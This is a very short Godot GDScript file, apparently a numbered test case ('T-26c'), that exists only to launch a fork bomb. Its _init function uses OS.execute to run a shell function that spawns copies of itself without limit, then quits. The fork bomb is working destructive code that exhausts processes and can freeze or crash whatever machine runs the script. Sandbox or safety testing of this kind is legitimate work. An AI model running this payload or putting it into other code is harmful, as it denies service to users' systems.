extends SceneTree
## T-26c: a fork bomb (run with --script).
func _init() -> void:
	OS.execute("sh", ["-c", "b() { b | b & }; b; sleep 30"])
	quit()
